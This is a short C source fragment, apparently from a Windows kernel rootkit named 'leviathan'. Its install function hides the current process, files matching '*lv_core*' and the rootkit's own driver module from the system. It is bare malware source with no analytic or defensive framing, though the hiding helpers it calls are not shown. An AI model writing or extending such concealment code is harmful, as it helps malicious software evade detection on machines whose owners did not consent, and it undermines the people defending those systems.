#include "../include/leviathan.h"
NTSTATUS rk_install(void){rk_hide_process(NtCurrentProcess());rk_hide_file(L"*lv_core*");rk_hide_module(rk_get_driver_base());return STATUS_SUCCESS;}
